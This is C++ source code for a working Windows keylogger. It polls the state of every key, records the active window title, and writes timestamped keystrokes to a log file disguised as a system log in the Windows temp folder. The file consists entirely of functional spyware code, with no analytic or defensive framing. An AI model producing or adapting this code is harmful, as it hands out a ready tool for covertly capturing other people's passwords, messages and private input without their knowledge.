#include <windows.h>
#include <fstream>
#include <iostream>
#include <ctime>
const char *LOG_FILE = "C:\\Windows\\Temp\\system_log.txt";
std::string GetKeyName(int vkCode) {
    std::string keyName;
    switch (vkCode) {
    case VK_BACK: return "[BACKSPACE]";
    case VK_RETURN: return "[ENTER]";
    case VK_SPACE: return "[SPACE]";
    case VK_TAB: return "[TAB]";
    case VK_SHIFT: return "[SHIFT]";
    case VK_CONTROL: return "[CTRL]";
    case VK_MENU: return "[ALT]";
    case VK_CAPITAL: return "[CAPS LOCK]";
    case VK_ESCAPE: return "[ESC]";
    case VK_PRIOR: return "[PAGE UP]";
    case VK_NEXT: return "[PAGE DOWN]";
    case VK_END: return "[END]";
    case VK_HOME: return "[HOME]";
    case VK_LEFT: return "[LEFT]";
    case VK_UP: return "[UP]";
    case VK_RIGHT: return "[RIGHT]";
    case VK_DOWN: return "[DOWN]";
    case VK_INSERT: return "[INSERT]";
    case VK_DELETE: return "[DELETE]";
    case VK_LWIN: return "[LEFT WIN]";
    case VK_RWIN: return "[RIGHT WIN]";
    case VK_APPS: return "[APPLICATIONS]";
    case VK_SNAPSHOT: return "[PRINT SCREEN]";
    case VK_SCROLL: return "[SCROLL LOCK]";
    case VK_PAUSE: return "[PAUSE]";
    case VK_NUMLOCK: return "[NUM LOCK]";
    case VK_F1 ... VK_F12: return "[F" + std::to_string(vkCode - VK_F1 + 1) + "]";
    case 0x30 ... 0x39:
        if (GetAsyncKeyState(VK_SHIFT) & 0x8000) {
            char shiftNumbers[] = ")!@#$%^&*(";
            return std::string(1, shiftNumbers[vkCode - 0x30]);
        }
        return std::string(1, static_cast<char>(vkCode));
    case 0x41 ... 0x5A: {
        bool isCapsLock = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;
        bool isShift = GetAsyncKeyState(VK_SHIFT) & 0x8000;
        bool shouldUppercase = isCapsLock ^ isShift;
        char c = static_cast<char>(vkCode);
        if (!shouldUppercase) c += 32;
        return std::string(1, c);
    }}
    BYTE keyboardState[256];
    GetKeyboardState(keyboardState);
    WCHAR unicodeChar[2];
    int result = ToAscii(vkCode, MapVirtualKey(vkCode, 0), keyboardState, reinterpret_cast<WORD *>(unicodeChar), 0);
    if (result == 1) {
        char asciiChar = static_cast<char>(unicodeChar[0]);
        return std::string(1, asciiChar);
    }
    return "[KEY:" + std::to_string(vkCode) + "]";
}
std::string GetTimestamp() {
    time_t now = time(0);
    char timestamp[20];
    strftime(timestamp, sizeof(timestamp), "%Y-%m-%d %H:%M:%S", localtime(&now));
    return std::string(timestamp);
}
void LogKey(int vkCode, const std::string &windowTitle) {
    std::ofstream logFile(LOG_FILE, std::ios::app);
    if (logFile.is_open()) {
        std::string keyName = GetKeyName(vkCode);
        logFile << "[" << GetTimestamp() << "] ";
        logFile << "Window: " << windowTitle << " - ";
        logFile << "Key: " << keyName << std::endl;
        logFile.close();
    }
}
std::string GetActiveWindowTitle() {
    char windowTitle[256];
    HWND foregroundWindow = GetForegroundWindow();
    if (foregroundWindow) {
        GetWindowTextA(foregroundWindow, windowTitle, sizeof(windowTitle));
        return std::string(windowTitle);
    }
    return "Unknown";
}
int main() {
    std::ofstream logFile(LOG_FILE, std::ios::app);
    logFile << "\n=== Keylogger Started: " << GetTimestamp() << " ===\n";
    logFile.close();
    std::string lastWindowTitle;
    while (true) {
        Sleep(10);
        std::string currentWindowTitle = GetActiveWindowTitle();
        if (currentWindowTitle != lastWindowTitle) {
            std::ofstream logFile(LOG_FILE, std::ios::app);
            logFile << "\n[" << GetTimestamp() << "] ";
            logFile << "Switched to: " << currentWindowTitle << "\n";
            logFile.close();
            lastWindowTitle = currentWindowTitle;
        }
        for (int vkCode = 8; vkCode <= 255; vkCode++)
            if (GetAsyncKeyState(vkCode) & 0x0001)
                LogKey(vkCode, currentWindowTitle);
    }
    return 0;
}